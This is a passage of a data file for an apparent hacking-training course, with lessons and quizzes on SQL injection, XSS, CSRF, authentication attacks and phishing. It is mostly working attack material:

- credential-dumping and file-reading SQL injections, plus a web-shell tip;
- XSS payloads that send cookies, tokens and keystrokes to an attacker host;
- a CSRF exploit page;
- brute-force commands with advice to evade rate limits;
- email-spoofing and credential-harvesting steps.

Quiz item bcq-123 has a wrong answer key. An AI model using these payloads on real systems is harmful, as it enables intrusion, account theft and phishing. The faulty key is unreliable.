curl "http://<target_ip>/api/products?id=1 ORDER BY 1--"
curl "http://<target_ip>/api/products?id=1 ORDER BY 2--"
curl "http://<target_ip>/api/products?id=1 ORDER BY 3--" # If this fails, we have 2 columns.
\`\`\`

**2. Identifying Data Types:**
We need to know which columns can display text.
\`\`\`bash
# Replace NULLs with strings to see where they appear on the page
curl "http://<target_ip>/api/products?id=1 UNION SELECT 'test1','test2'"
\`\`\`

**3. Extracting System Information:**
\`\`\`bash
# Get the current database user and name
curl "http://<target_ip>/api/products?id=1 UNION SELECT user(),database()"
\`\`\`

**4. Concatenating Multiple Columns:**
If only one column is displayed, combine your data into a single string.
\`\`\`bash
# Use CONCAT to pull user:pass in one go
curl "http://<target_ip>/api/products?id=1 UNION SELECT CONCAT(username,':',password),NULL FROM users"
\`\`\`

**5. Bypassing Filters with Hex Encoding:**
If the WAF blocks 'users', encode the table name in hex.
\`\`\`bash
# 'users' in hex = 0x7573657273
curl "http://<target_ip>/api/products?id=1 UNION SELECT password,NULL FROM users WHERE username=0x61646d696e"
\`\`\`

**6. Reading Files from the OS:**
In high-privilege scenarios, the database can read local files.
\`\`\`bash
# Attempt to read the system passwd file
curl "http://<target_ip>/api/products?id=1 UNION SELECT LOAD_FILE('/etc/passwd'),NULL"
\`\`\`

*Operative Insight:* Always check if you can write files too! \`SELECT ... INTO OUTFILE '/var/www/html/shell.php'\` is how an Qyvora operative turns a SQL injection into a full web shell.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-103',
                  question: 'Why must you first determine the number of columns when using a UNION-based injection?',
                  options: [
                    'The UNION operator requires both queries to return the same number of columns',
                    'It speeds up the scan',
                    'It bypasses the WAF',
                    'It avoids duplicate rows only in MySQL',
                  ],
                  correctIndex: 0,
                  explanation: 'UNION requires matching column counts in both SELECTs.',
                },
                {
                  id: 'bcq-104',
                  question: "If a WAF blocks the word 'users', how can you still reference that table name?",
                  options: [
                    'Encode it in hex, e.g. 0x7573657273',
                    'Use a synonym',
                    'Add a comment',
                    'Change case to Users',
                  ],
                  correctIndex: 0,
                  explanation: "Hex-encoding the table name (0x7573657273 = 'users') bypasses keyword filters.",
                },
              ],
            },
            {
              title: 'Automation & Precision: Sqlmap Mastery',
              instruction:
                `Manual injection is for discovery; \`sqlmap\` is for industrial-scale extraction. As an Qyvora operative, you must master the flags of this powerful engine to bypass WAFs and automate the tedious parts of the engagement.

**1. Basic Automated Probing:**
\`\`\`bash
# Detect and confirm the injection point
sqlmap -u "http://<target_ip>/api/products?id=1" --batch
\`\`\`

**2. Enumerating the Infrastructure:**
\`\`\`bash
# List all databases and identify the current user's privileges
sqlmap -u "http://<target_ip>/api/products?id=1" --dbs --is-dba
\`\`\`

**3. Targeting Specific Data:**
\`\`\`bash
# Dump the 'users' table from the 'qyvora_prod' database
sqlmap -u "http://<target_ip>/api/products?id=1" -D qyvora_prod -T users --dump
\`\`\`

**4. Handling POST Requests & Cookies:**
\`\`\`bash
# Use a request file captured from Burp Suite (The Pro way)
sqlmap -r request.txt --level 3 --risk 2

# Provide your session cookie to bypass login walls
sqlmap -u "http://<target_ip>/admin/view?id=1" --cookie="session=trainee_123"
\`\`\`

**5. Evading WAF/IDS with Tampers:**
If your scan is being blocked, change the signature of your payloads.
\`\`\`bash
# Use the 'space2comment' tamper to bypass simple keyword filters
sqlmap -u "http://<target_ip>/api/products?id=1" --tamper=space2comment
\`\`\`

**6. Gaining System-Level Access:**
\`\`\`bash
# Attempt to spawn an interactive OS shell (Requires high DB privileges)
sqlmap -u "http://<target_ip>/api/products?id=1" --os-shell
\`\`\`

*Final Training Project:* Perform a full audit of the Qyvora target app. Document the vulnerable parameter, the database version, and extract the admin hash. Then, write a one-paragraph 'Remediation Guide' for the developers, explaining how to use **Parameterized Queries** to kill this bug forever.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-105',
                  question: 'Which sqlmap flag lists all databases and checks if the current user is a DBA?',
                  options: [
                    '--dbs --is-dba',
                    '--batch',
                    '--tamper=space2comment',
                    '-r request.txt',
                  ],
                  correctIndex: 0,
                  explanation: '--dbs lists databases and --is-dba checks database admin privileges.',
                },
                {
                  id: 'bcq-106',
                  question: 'Which sqlmap feature is used to evade WAF/IDS by altering payload signatures?',
                  options: [
                    '--tamper',
                    '--cookie',
                    '--level 3',
                    '--dump',
                  ],
                  correctIndex: 0,
                  explanation: 'Tampers like space2comment change payloads to evade filters.',
                },
              ],
            },
          ],
        },
        {
          id: 'room4',
          title: 'XSS & CSRF',
          overview:
            "The browser is the most dangerous environment in the digital world. In this room, you will master client-side exploitation, learning how to execute your own code in the context of other users' browsers (XSS) and trick them into performing actions they never intended (CSRF). To train like a hacker is to weaponize the very trust that the web is built on.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'Cross-Site Scripting (XSS): Code Execution',
              instruction:
                `XSS isn't just about 'alerts'; it's about full JavaScript execution in a victim's session. To become an Qyvora operative, you must learn to identify where an application fails to 'sanitize' user input, allowing your payload to be rendered as code.

**1. Reflected XSS (The Immediate Echo):**
The payload is sent in the URL and reflected back.
\`\`\`bash
# Basic alert to prove execution
curl "http://<target_ip>/search?q=<script>alert('Qyvora')</script>"

# Bypassing simple filters with an image tag
curl "http://<target_ip>/search?q=<img src=x onerror=alert(1)>"
\`\`\`

**2. Stored XSS (The Persistent Trap):**
The payload is saved on the server (e.g., in a comment or profile).
\`\`\`bash
# Submit a payload via a POST request to the comments section
curl -d "comment=<script>fetch('http://<attacker_ip>/log?c=' %2b document.cookie)</script>" -X POST http://<target_ip>/api/comments
\`\`\`

**3. DOM-Based XSS (The Client-Side Shadow):**
The vulnerability lives in the client-side JavaScript, not the server response.
\`\`\`text
Target URL: http://<target_ip>/dashboard#user=<img src=x onerror=alert(1)>
# (The payload after '#' is never sent to the server but processed by the browser)
\`\`\`

**4. Bypassing Script-Tag Filters:**
\`\`\`bash
# Use SVG tags for execution
curl "http://<target_ip>/search?q=<svg/onload=alert(1)>"

# Use encoded characters to hide the payload
curl "http://<target_ip>/search?q=%3cscript%3ealert(1)%3c/script%3e"
\`\`\`

**5. Testing for Filter Weaknesses:**
\`\`\`bash
# Check if the application removes 'script' tags but leaves the inner content
curl "http://<target_ip>/search?q=<scr<script>ipt>alert(1)</script>"
\`\`\`

**6. Automated XSS Probing:**
\`\`\`bash
# Use Nmap scripts to find common XSS points
nmap -p 80 --script http-xssed <target_ip>
\`\`\`

*Operative Drill:* Why is Stored XSS considered more dangerous than Reflected XSS in a professional engagement? How can an Qyvora operative use Stored XSS to compromise an entire organization?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-107',
                  question: 'Which type of XSS is stored on the server (e.g. in a comment or profile) and runs for every visitor?',
                  options: [
                    'Stored XSS',
                    'Reflected XSS',
                    'DOM XSS',
                    'Blind XSS',
                  ],
                  correctIndex: 0,
                  explanation: 'Stored (persistent) XSS is saved server-side and executes for all users.',
                },
                {
                  id: 'bcq-108',
                  question: "Why is a payload placed after the '#' in a URL (e.g. #user=<img ...>) considered DOM-based?",
                  options: [
                    'It is processed by client-side JavaScript and never sent to the server',
                    'It is encrypted',
                    'It runs on the server',
                    'It is always blocked',
                  ],
                  correctIndex: 0,
                  explanation: 'DOM XSS lives in client-side JS; the # fragment never reaches the server.',
                },
              ],
            },
            {
              title: 'XSS Impact: Weaponizing the Session',
              instruction:
                `An Qyvora operative doesn't stop at an \`alert()\`. The goal of XSS is to gain control. By stealing session cookies or capturing keystrokes, you can effectively become the victim within the application.

**1. Cookie Theft & Exfiltration:**
\`\`\`javascript
// Payload to send the victim's session cookie to your listener
<script>
    fetch('http://<attacker_ip>/steal?cookie=' + btoa(document.cookie));
</script>
\`\`\`

**2. Capturing the CSRF Token:**
If an app has CSRF protection, use XSS to read the token and bypass it.
\`\`\`javascript
// Read a hidden input field named 'csrf_token'
<script>
    var token = document.getElementsByName('csrf_token')[0].value;
    fetch('http://<attacker_ip>/token?v=' + token);
</script>
\`\`\`

**3. Keystroke Logging (Keylogger):**
\`\`\`javascript
// Record every key the user types on the page
<script>
    document.onkeypress = function(e) {
        fetch('http://<attacker_ip>/keys?k=' + e.key);
    };
</script>
\`\`\`

**4. Setting up the Operative Listener:**
\`\`\`bash
# Use Netcat to catch the incoming cookies/keys
nc -lvnp 80

# Use a simple Python server for multi-user logging
python3 -m http.server 80
\`\`\`

**5. Decoding the Stolen Goods:**
\`\`\`bash
# Decode the Base64 cookie received in your logs
echo "c2Vzc2lvbj10cmFpbmVlXzEyMw==" | base64 -d
\`\`\`

**6. Forcing a Redirect (Phishing):**
\`\`\`javascript
// Silently redirect the user to a fake login page
<script>
    window.location.replace('http://<target_ip>');
</script>
\`\`\`

*Training Task:* Identify a page on the Qyvora target that reflects your name. Inject a payload that changes the background color of the page to black. Then, upgrade it to a payload that logs \`document.domain\` to your console.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-109',
                  question: 'Which payload is the primary weapon when an XSS is found?',
                  options: [
                    "Stealing the victim's session cookie via fetch()",
                    'Running nmap',
                    'Sending a DNS query',
                    'Uploading a file',
                  ],
                  correctIndex: 0,
                  explanation: 'XSS lets you steal session cookies to impersonate the victim.',
                },
                {
                  id: 'bcq-110',
                  question: 'Which cookie attribute could have prevented the XSS-based cookie theft above?',
                  options: [
                    'HttpOnly',
                    'SameSite only',
                    'Secure only',
                    'Max-Age',
                  ],
                  correctIndex: 0,
                  explanation: 'HttpOnly prevents JavaScript from reading the cookie.',
                },
              ],
            },
            {
              title: 'Cross-Site Request Forgery (CSRF): The Forced Action',
              instruction:
                `CSRF is the art of 'Identity Theft by Proxy.' It works because browsers automatically include cookies with requests to a domain, allowing an Qyvora operative to force a victim to perform actions (like changing a password) simply by visiting a malicious page.

**1. Identifying Vunerable Actions:**
Look for state-changing requests (POST/PUT/DELETE) that lack a random token.
\`\`\`http
POST /api/user/change-email HTTP/1.1
Host: <target_ip>
Cookie: session=victim_token

email=hacker@<target_ip>
\`\`\`

**2. Crafting the Exploit Page:**
\`\`\`html
<!-- Hosted on <attacker_ip> -->
<html>
  <body onload="document.forms[0].submit()">
    <form action="http://<target_ip>/api/user/change-email" method="POST">
      <input type="hidden" name="email" value="hacker@<target_ip>" />
    </form>
  </body>
</html>
\`\`\`

**3. Testing for Token Presence via CLI:**
\`\`\`bash
# Check the raw HTML of a form for a CSRF token
curl -s http://<target_ip>/settings | grep -i "token"
\`\`\`

**4. Bypassing Weak Token Validation:**
\`\`\`bash
# Try removing the token entirely to see if the server still accepts the request
curl -d "email=<attacker_ip>" -X POST http://<target_ip>/api/user/change-email

# Try using a token from a different user session
curl -b "session=hacker_token" -d "token=VICTIM_TOKEN" ...
\`\`\`

**5. Exploiting GET-Based CSRF:**
(The easiest to exploit, can be triggered via a simple \`<img>\` tag)
\`\`\`html
<img src="http://<target_ip>/api/admin/delete-user?id=100" style="display:none;" />
\`\`\`

**6. Analyzing the 'Referer' Check:**
\`\`\`bash
# Test if the server only checks the Referer header (spoof it!)
curl -e "http://<target_ip>/" -d "action=delete" http://<target_ip>/api/data
\`\`\`

*Operative Insight:* CSRF tokens must be **Random, Unique per session, and Validated on the server**. If any of these are missing, the Qyvora operative has an opening.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-111',
                  question: 'Why does CSRF work?',
                  options: [
                    'Browsers automatically include cookies with requests to a domain, so a malicious page can force actions',
                    'The server trusts all GET requests',
                    'Firewalls are disabled',
                    'SQL is injected into cookies',
                  ],
                  correctIndex: 0,
                  explanation: "CSRF abuses the browser automatically sending the victim's cookies with requests.",
                },
                {
                  id: 'bcq-112',
                  question: 'Which protection makes a site resistant to CSRF?',
                  options: [
                    'A random token unique per session validated server-side',
                    'Removing all headers',
                    'Using GET for state changes',
                    'Storing the token in the URL',
                  ],
                  correctIndex: 0,
                  explanation: 'Validating a random, per-session token stops forged requests.',
                },
              ],
            },
            {
              title: 'Defensive Engineering: Content Security Policy',
              instruction:
                `To train like a hacker is to understand the ultimate defense: the Content Security Policy (CSP). CSP is a set of rules that tells the browser which scripts are 'legal,' effectively killing most XSS attacks if implemented correctly.

**1. Auditing a CSP Header:**
\`\`\`bash
# Extract and analyze the CSP header of a target
curl -s -I http://<target_ip> | grep -i "Content-Security-Policy"
\`\`\`

**2. Identifying 'Unsafe' Directives:**
A CSP that allows \`unsafe-inline\` is essentially useless against XSS.
\`\`\`text
Policy: script-src 'self' 'unsafe-inline';
# (This allows any <script> tag on the page to execute!)
\`\`\`

**3. Testing CSP Restrictions:**
\`\`\`bash
# Try to load a script from an external domain
curl "http://<target_ip>/search?q=<script src='http://<attacker_ip>/xss.js'></script>"
# (The browser will block this if 'script-src' is set to 'self')
\`\`\`

**4. Remediation: Proper Output Encoding:**
\`\`\`javascript
// VULNERABLE:
element.innerHTML = userInput;

// SECURE:
element.textContent = userInput;
\`\`\`

**5. Secure Cookie Attributes (The Last Line):**
\`\`\`bash
# Ensure cookies are protected even if XSS occurs
# Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Strict
\`\`\`

**6. Implementing CSRF Protections:**
\`\`\`javascript
// SECURE: Verify a random token on every POST request
if (req.body.csrf_token !== req.session.csrf_token) {
    throw new Error("Potential CSRF attack detected!");
}
\`\`\`

*Final Training Insight:* The war between XSS/CSRF and CSP/Tokens is a game of details. One missing 'HttpOnly' flag or one 'unsafe-eval' in a CSP can be the difference between a secure app and a total compromise. Train like a hacker, build like an engineer.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-113',
                  question: 'Which CSP directive would make the policy effectively useless against XSS?',
                  options: [
                    "script-src 'self' 'unsafe-inline'",
                    "script-src 'self'",
                    "default-src 'self'",
                    "object-src 'none'",
                  ],
                  correctIndex: 0,
                  explanation: "Allowing 'unsafe-inline' lets any inline script execute, defeating CSP.",
                },
                {
                  id: 'bcq-114',
                  question: 'Which coding change is the SECURE alternative to element.innerHTML = userInput?',
                  options: [
                    'element.textContent = userInput',
                    'document.write(userInput)',
                    'innerHTML with a sanitizer of unknown quality',
                    'eval(userInput)',
                  ],
                  correctIndex: 0,
                  explanation: 'textContent treats the value as text, preventing HTML/script execution.',
                },
              ],
            },
          ],
        },
        {
          id: 'room5',
          title: 'Authentication Attacks',
          overview:
            "Authentication is the front door of every application, and it is often left unlocked. To become an Qyvora operative, you must learn to pick that lock without leaving a scratch. This room covers brute force, session attacks, token analysis, and the full range of authentication weaknesses that separate a hardened target from a compromised one.",
          estimatedMinutes: 30,
          steps: [
            {
              title: 'Brute Force and Password Spraying',
              instruction:
                `Brute force attacks try every possible password. Password spraying tries one common password against many accounts. Both are used to gain initial access.

**Brute force with Hydra:**
\`\`\`bash
# Brute force HTTP POST login form
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
      http-post-form "<target_site>/login:username=^USER^&password=^PASS^:Invalid credentials"

# Brute force SSH
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.1

# Brute force with a username list
hydra -L users.txt -P passwords.txt http-post-form \
      "<target_site>/login:username=^USER^&password=^PASS^:Invalid"

# Password spraying (one password, many users)
hydra -L users.txt -p "Password123!" http-post-form \
      "<target_site>/login:username=^USER^&password=^PASS^:Invalid"
\`\`\`

**Brute force with Burp Suite Intruder:**
1. Capture the login request in Burp Proxy
2. Right-click → Send to Intruder
3. In Intruder → Positions, mark the password field with §
4. In Intruder → Payloads, load a wordlist
5. Start the attack
6. Sort by response length, a different length usually indicates success

**What to look for in the application's response:**
- Does it lock out after N failed attempts? (good security control)
- Does it throttle (slow down) after failures? (good)
- Does it do nothing? (vulnerable to brute force)
- Does it reveal whether the username exists? (username enumeration)

**Hacker's Insight:** In real engagements, rate limiting is your biggest enemy. If you see a 429 (Too Many Requests) or progressively slower responses, the target has countermeasures. Rotate your IPs using a proxy chain to bypass IP-based throttling — a simple \`--proxy\` flag in Hydra can keep you in the game.

Attempt a brute force on the demo login. Document the application's response to repeated failures. What countermeasures does it have, and how would you bypass them?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-115',
                  question: 'What is the difference between brute force and password spraying?',
                  options: [
                    'Brute force tries many passwords against one user; spraying tries one password against many users',
                    'Spraying uses GUI tools while brute force uses CLI',
                    'They are identical',
                    'Spraying is always legal',
                  ],
                  correctIndex: 0,
                  explanation: 'Brute force targets one user with many passwords; spraying uses one password across many users.',
                },
                {
                  id: 'bcq-116',
                  question: 'If you see a 429 (Too Many Requests) or progressively slower responses, what has the target implemented?',
                  options: [
                    'Rate limiting/throttling, which you may bypass with a proxy chain',
                    'A firewall that blocks all traffic',
                    'End-to-end encryption',
                    'A honeypot database',
                  ],
                  correctIndex: 0,
                  explanation: 'Rate limiting countermeasures need bypass techniques like rotating IPs.',
                },
              ],
            },
            {
              title: 'Session Token Analysis',
              instruction:
                `Session tokens are the keys to authenticated sessions. Weak tokens can be predicted or forged.

**Analysing session tokens:**
\`\`\`bash
# Log in multiple times and collect session tokens
curl -v -c - -d "username=admin&password=test" http://<target_site>/login 2>&1 | grep "Set-Cookie"

# Decode a base64 token
echo "dXNlcjoxMjM0NTY=" | base64 -d
# Output: user:123456

# Decode a JWT token (JSON Web Token)
# JWT format: header.payload.signature (base64url encoded)
echo "eyJ1c2VyIjoiYWRtaW4ifQ==" | base64 -d
# Output: {"user":"admin"}
\`\`\`

**What makes a session token weak:**
- **Predictable**: sequential numbers, timestamps, or simple patterns
- **Short**: fewer than 128 bits of entropy
- **Not invalidated on logout**: the token remains valid after the user logs out
- **Not rotated after privilege change**: the same token is used before and after login

**Testing token invalidation:**
\`\`\`bash
# 1. Log in and capture the session token
# 2. Log out
# 3. Try to use the old token to access a protected page
curl -b "session=old_token_here" http://<target_site>/dashboard

# If you get a 200 response, the token was not invalidated on logout
\`\`\`

Log in to the demo application. Collect 5 session tokens from 5 separate logins. Are they random? Are they predictable? Log out and test whether the token is still valid.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-117',
                  question: 'What makes a session token weak?',
                  options: [
                    'It is predictable (sequential/timestamp) or short with low entropy',
                    'It is longer than 128 bits',
                    'It is regenerated on login',
                    'It uses HttpOnly',
                  ],
                  correctIndex: 0,
                  explanation: 'Predictable or short tokens can be predicted or forged.',
                },
                {
                  id: 'bcq-118',
                  question: 'A token that remains valid after logout indicates:',
                  options: [
                    'The token was not invalidated, a security weakness',
                    'Good session hygiene',
                    'The server is load-balanced',
                    'Cookies are encrypted',
                  ],
                  correctIndex: 0,
                  explanation: 'Tokens not invalidated on logout stay usable, which is a weakness.',
                },
              ],
            },
            {
              title: 'Session Fixation and Hijacking',
              instruction:
                `Session fixation forces a victim to use a known session ID. Session hijacking steals an existing session token.

**Session fixation attack:**
\`\`\`bash
# 1. Attacker gets a valid (unauthenticated) session token from the server
curl http://<target_site>/  # Server sets: Set-Cookie: session=KNOWN_TOKEN

# 2. Attacker tricks the victim into using this token
# (via a link: http://<target_site>/login?session=KNOWN_TOKEN)

# 3. Victim logs in, if the server does not rotate the token on login,
#    the attacker's known token is now authenticated

# 4. Attacker uses the known token to access the victim's account
curl -b "session=KNOWN_TOKEN" http://<target_site>/dashboard
\`\`\`

**Testing for session fixation:**
\`\`\`bash
# 1. Get a session token before logging in
BEFORE_LOGIN=$(curl -c - http://<target_site>/ 2>&1 | grep session | awk '{print $7}')

# 2. Log in
curl -b "session=$BEFORE_LOGIN" -d "username=admin&password=test" http://<target_site>/login

# 3. Check if the token changed after login
AFTER_LOGIN=$(curl -c - -b "session=$BEFORE_LOGIN" http://<target_site>/dashboard 2>&1 | grep session | awk '{print $7}')

echo "Before: $BEFORE_LOGIN"
echo "After: $AFTER_LOGIN"
# If they are the same, the application is vulnerable to session fixation
\`\`\`

**Session hijacking via XSS:**
If you have XSS, you can steal the session cookie and use it to impersonate the victim, this is why HttpOnly cookies are important.

Test the demo application for session fixation. Document whether the session token changes after login.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-119',
                  question: 'How does a session fixation attack work?',
                  options: [
                    "The attacker forces the victim to use a known session ID, and if the token isn't rotated on login it becomes authenticated",
                    'The attacker steals the token via XSS',
                    'The attacker floods the server',
                    'The attacker guesses random tokens',
                  ],
                  correctIndex: 0,
                  explanation: "Fixation pre-sets a known token; if the server doesn't rotate it on login, the attacker can use it.",
                },
                {
                  id: 'bcq-120',
                  question: 'Which test confirms session fixation?',
                  options: [
                    'Check whether the session token changes after login',
                    'Check for HttpOnly flag',
                    'Count failed logins',
                    'Check the CSP header',
                  ],
                  correctIndex: 0,
                  explanation: 'If the token is identical before and after login, the site is vulnerable to fixation.',
                },
              ],
            },
            {
              title: 'Authentication Findings Report',
              instruction:
                `Write a complete authentication assessment report for the demo application.

**Structure your report as follows:**

**Executive Summary:** One paragraph describing the overall authentication security posture.

**Finding 1 — No Account Lockout:**
\`\`\`bash
Title: No Account Lockout on Login Endpoint
Severity: Medium
Evidence: 100 failed login attempts were made without any lockout or throttling.
          Command used: hydra -l admin -P wordlist.txt http-post-form "..."
Impact: An attacker can brute force user passwords without restriction.
Remediation: Implement account lockout after 5-10 failed attempts.
             Implement CAPTCHA or rate limiting on the login endpoint.
\`\`\`

**Finding 2 — Session Token Not Invalidated on Logout:**
\`\`\`bash
Title: Session Token Remains Valid After Logout
Severity: High
Evidence: After logging out, the session token [TOKEN] was used to access
          /dashboard and received a 200 response.
Impact: If a session token is stolen (via XSS, network interception, or
        log exposure), it remains valid indefinitely after the user logs out.
Remediation: Invalidate session tokens server-side on logout.
             Implement session expiry (e.g. 30 minutes of inactivity).
\`\`\`

Write findings for every authentication weakness you discovered. Be specific, include the exact evidence, the HTTP requests and responses, and concrete remediation steps.

**Mini-Challenge: Chain the Weaknesses**

Combine everything you've learned into a single real-world attack scenario:

\`\`\`bash
# 1. Enumerate valid usernames by observing login error messages
# 2. Password spray the discovered users with 'Spring2026!'
# 3. Capture the session token of a successful login
# 4. Decode the token to inspect its contents
# 5. Test if the token survives logout
# 6. Attempt to access the admin endpoint with the still-valid token
\`\`\`

Document each step with the actual commands you ran. If any step fails, explain *why*, understanding the defense is as important as understanding the attack.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-121',
                  question: 'What is the purpose of a professional authentication findings report?',
                  options: [
                    'To document evidence, impact, and concrete remediation for each weakness',
                    "To advertise the hacker's skills",
                    'To list company passwords',
                    'To replace the vulnerability scanner',
                  ],
                  correctIndex: 0,
                  explanation: 'A good report includes specific evidence, impact, and remediation for each finding.',
                },
                {
                  id: 'bcq-122',
                  question: 'In the report, each finding should include:',
                  options: [
                    'Title, severity, evidence, impact, and remediation',
                    'Just a screenshot',
                    'Only a patch file',
                    'Recommendations for new tools',
                  ],
                  correctIndex: 0,
                  explanation: 'Findings are documented with title, severity, evidence, impact, and remediation.',
                },
              ],
            },
          ],
        },
      ],
    },

    // ── PHASE 5: SOCIAL ENGINEERING (moduleId: 5, 3 rooms) ──────────────────
    {
      id: 'phase5',
      title: 'Social Engineering',
      codename: 'PHASE 5',
      color: PHASE_COLORS.phase5,
      rooms: [
        {
          id: 'room1',
          title: 'Phishing & Pretexting',
          overview:
            "The most sophisticated firewall in the world is useless if a user is tricked into opening the gate. In this room, you will master the art of 'Human Hacking,' learning the psychological triggers and technical spoofing methods used by Qyvora operatives to bypass digital defenses. To train like a hacker is to understand that the human brain is the most vulnerable OS on the network.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'The Psychology of Influence',
              instruction:
                `To become a hacker, you must learn to speak the language of the target's subconscious. Social engineering isn't about lying; it's about creating a reality where compliance is the only logical choice.

**The Six Principles of Qyvora Influence:**

1.  **Authority:** Impersonating IT support or an executive.
2.  **Urgency:** Creating a 'crisis' that requires immediate action.
3.  **Social Proof:** Implying that 'everyone else' has already complied.
4.  **Liking:** Building a rapport through shared interests or common ground.
5.  **Reciprocity:** Giving a small 'gift' to induce a feeling of obligation.
6.  **Commitment:** Getting a small 'Yes' before asking for the 'Big Win.'

**Analyzing Technical Metadata:**
\`\`\`bash
# Extract metadata from a target's public image to find GPS coordinates (Liking/Authority)
exiftool target_photo.webp | grep -i "GPS"

# Build a custom wordlist from the target's website to craft a believable pretext
cewl -d 2 -m 5 http://<target_ip> -w custom_pretext.txt
\`\`\`

**Identifying Employee Patterns:**
\`\`\`bash
# Search for target employees on LinkedIn via Google Dorking
site:<social_professional_site>/in "Qyvora" "Engineer"

# Construct a list of potential targets based on job titles
echo "admin@<target_ip>" >> targets.txt
echo "hr@<target_ip>" >> targets.txt
\`\`\`

**Simulating a Social Engineering Scenario:**
\`\`\`bash
# Generate a list of 'typosquat' domains to use in a phishing campaign
dnstwist --format csv <target_ip> > typosquats.csv
\`\`\`

*Operative Drill:* Look at a real phishing email. Identify the 'Call to Action.' Does it use Urgency ("Reset now") or Authority ("By order of the CEO")? How would an Qyvora operative combine both?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-123',
                  question: "Which principle of influence creates a 'crisis' that requires immediate action?",
                  options: [
                    'Urgency',
                    'Liking',
                    'Reciprocity',
                    'Social Proof',
                  ],
                  correctIndex: 1,
                  explanation: 'Urgency fabricates a crisis to force immediate compliance.',
                },
                {
                  id: 'bcq-124',
                  question: "Giving a small 'gift' to induce a feeling of obligation is which principle?",
                  options: [
                    'Reciprocity',
                    'Authority',
                    'Commitment',
                    'Scarcity',
                  ],
                  correctIndex: 0,
                  explanation: 'Reciprocity leverages the obligation felt after receiving a gift.',
                },
              ],
            },
            {
              title: 'Anatomy of a Spoofed Engagement',
              instruction:
                `A successful phishing campaign requires technical precision. To train like a hacker is to understand the protocols that govern email trust, and how to bypass them. You must learn to forge headers and create deceptive payloads that look identical to legitimate communication.

**1. Technical Spoofing Drills:**
\`\`\`bash
# Check if a target's domain has a weak SPF policy (Allows spoofing)
dig <target_domain> TXT | grep "v=spf1"

# Verify if DKIM or DMARC is implemented correctly
dig _dmarc.<target_ip> TXT
\`\`\`

**2. Crafting the Malicious Link:**
\`\`\`bash
# Use a URL shortener to hide the true destination (e.g., bit.ly)
# http://bit.ly/qyvora-training -> http://<attacker_ip>/login-clone

# Create an HTML-encoded link to bypass basic scanners
echo -n "http://<attacker_ip>/steal" | base64
# aHR0cDovL2hhY2tlci5sYWIvc3RlYWw=
\`\`\`

**3. Simulating Sender Forgery:**
\`\`\`bash
# Use 'sendemail' to simulate a spoofed message (requires an open relay)
sendemail -f admin@<target_ip> -t trainee@target.local -u "URGENT: Password Reset" -m "Click here: http://<attacker_ip>/reset"
\`\`\`

**4. Harvesting OSINT for the Pretext:**
\`\`\`bash
# Find old email addresses associated with the target domain
theHarvester -d <target_ip> -l 500 -b google
\`\`\`

**5. Building a Credential Harvester:**
Clone the target's login page using \`httrack\` or the Social Engineer Toolkit (SET).
\`\`\`bash
# Clone a single page for a phishing landing site
httrack "http://<target_ip>/login" -O "./clone_site"
\`\`\`

**6. Analyzing Email Headers (Surveillance):**
\`\`\`bash
# Extract the IP address of the true sending server from raw headers
grep "Received: from" raw_email.txt | awk '{print $4}'
\`\`\`

*Hacker's Strategy:* A 'Lookalike Domain' (e.g., \`<lookalike_domain>\` with an 'l') is often more effective than direct spoofing, as it bypasses modern SPF/DKIM checks entirely.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-125',
                  question: 'Which DNS record, if weak, allows an attacker to spoof email from a target domain?',
                  options: [
                    'SPF (v=spf1)',
                    'MX record',
                    'AAAA record',
                    'CNAME record',
                  ],
                  correctIndex: 0,
                  explanation: 'A weak SPF policy allows email spoofing from the domain.',
                },
                {
                  id: 'bcq-126',
                  question: "Why is a 'lookalike domain' often more effective than direct spoofing?",
                  options: [
                    'It bypasses modern SPF/DKIM checks entirely',
                    'It is faster to register',
                    'It is always encrypted',
                    'It avoids all password policies',
                  ],
                  correctIndex: 0,
                  explanation: 'Lookalike domains bypass SPF/DKIM checks, which only verify the exact domain name.',
                },
              ],
            },
            {
              title: 'Pretexting & Vishing: The Vocal Exploit',
              instruction:
                `Vishing (Voice Phishing) is the live execution of a pretext. To become a hacker, you must learn to maintain a persona under pressure, using the 'Reason-Request-Urgency' framework to extract information in real-time.

**1. The Pretext Blueprint:**
- **The Role:** Who are you? (IT Helpdesk, External Auditor, New Hire).
- **The Reason:** Why are you calling? (Critical patch, mandatory survey).
- **The Hook:** What do you want? (VPN token, private IP, manager's name).
- **The Deadline:** Why now? (Server reboot in 10 mins).

**2. Weaponizing Internal Knowledge:**
\`\`\`bash
# Find the company's phone extension pattern
site:<target_domain> "Phone:" "Ext"

# Build a list of internal department names to sound 'Local'
curl -s http://<target_ip>/about | grep -i "Department"
\`\`\`

**3. Simulating a Vishing Target List:**
\`\`\`bash
# Extract names and titles from the target's 'Team' page
curl -s http://<target_ip>/team | grep "<h3>" | sed 's/<[^>]*>//g'
\`\`\`

**4. Spoofing Caller ID (Concept):**
Operatives use VoIP services to change the outgoing 'From' number to match the target's internal IT department.

**5. Using 'Background Noise' for Credibility:**
Playing a recording of a busy call center or server room during the call to reinforce the IT Helpdesk pretext.

**6. Automated Target Profiling:**
\`\`\`bash
# Search for target mentions in news or press releases to find 'Hooks'
site:news.<search_engine> "Qyvora" "Acquisition"
\`\`\`

*Training Task:* You are pretending to be James from IT. Your goal is to get a trainee to reveal their 'Agent ID.' Write a 3-sentence script that uses the **Reciprocity** principle (give a tip, get an ID).`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-127',
                  question: "What does 'vishing' stand for?",
                  options: [
                    'Voice phishing',
                    'Video phishing',
                    'Virtual hacking',
                    'Verified phishing',
                  ],
                  correctIndex: 0,
                  explanation: 'Vishing is voice phishing - executing a pretext over a live call.',
                },
                {
                  id: 'bcq-128',
